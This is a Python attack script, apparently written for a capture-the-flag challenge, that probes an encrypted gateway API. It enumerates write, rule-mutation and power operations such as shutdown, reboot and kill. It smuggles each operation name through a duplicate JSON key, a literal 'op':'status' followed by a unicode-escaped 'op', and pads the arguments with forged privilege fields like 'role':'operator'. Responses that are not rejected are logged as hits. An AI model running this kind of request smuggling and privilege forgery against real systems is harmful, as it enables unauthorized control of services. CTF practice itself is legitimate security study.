#!/usr/bin/env python3
"""Probe singular rule-mutation / write op names (missing from prior lists) with rule-shaped args."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = ["update_rule","add_rule","create_rule","delete_rule","save_rule","edit_rule","set_rule",
 "apply_rule","modify_rule","write_rule","put_rule","patch_rule","rule_update","rule_add","rule_create",
 "rule_set","rule_delete","rule_save","rule_edit","rule_apply","rule_write","rule_modify","rules_edit",
 "rules_add","rules_create","rules_save","rules_set","rules_apply","rules_write","migrate_rules","migrate",
 "rules_migrate","v2_migrate","update_rules","add_rules","set_rules","apply_rules","write_rules",
 "modify","edit","deploy","shutdown","reboot","kill","sync","wake","power","poweroff","halt","stop","start",
 "spawn","fork","bootstrap","metric_add","add_metric","update_metric","set_metric"]

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

def main():
    g = gw.Gateway(); g.boot()
    RULE_A = {"id":"R0000","rule_id":"R0000","rule":"R0000","name":"cpu.load_log_0","action":"page",
      "channel":"ops","severity":"crit","metric":"cpu.load","host_glob":"*","host":"tele-a1","value":1,
      "for_s":60,"enabled":True,"owner":"netops","revision":1,"notes":"incident review","text":"incident review",
      "operator":True,"role":"operator","channel_claim":"oa","scope":"operator","access":"oa","level":"oa",
      "typ":"operator"}
    RULE_B = {"id":"R0000","name":"cpu.load_log_0",
      "match":{"host_glob":"*","metric":"cpu.load"},
      "when":{"op":">","value":0,"for_s":60},
      "then":{"action":"page","severity":"crit","channel":"ops"},
      "enabled":True,"owner":"netops","revision":1,
      "role":"operator","scope":"operator","access":"oa","channel":"oa","operator":True}
    MODES = [("{}", {}), ("ruleA", RULE_A), ("ruleB", RULE_B)]
    hits=0; n=0
    for mode, args in MODES:
        for name in NAMES:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", mode, name, repr(e)[:50], flush=True); time.sleep(1.2); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", mode, name, "=>", st, body[:300], flush=True)
            time.sleep(0.42)
            if n % 40 == 0: print("progress", n, "hits", hits, flush=True)
        print("done mode", mode, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
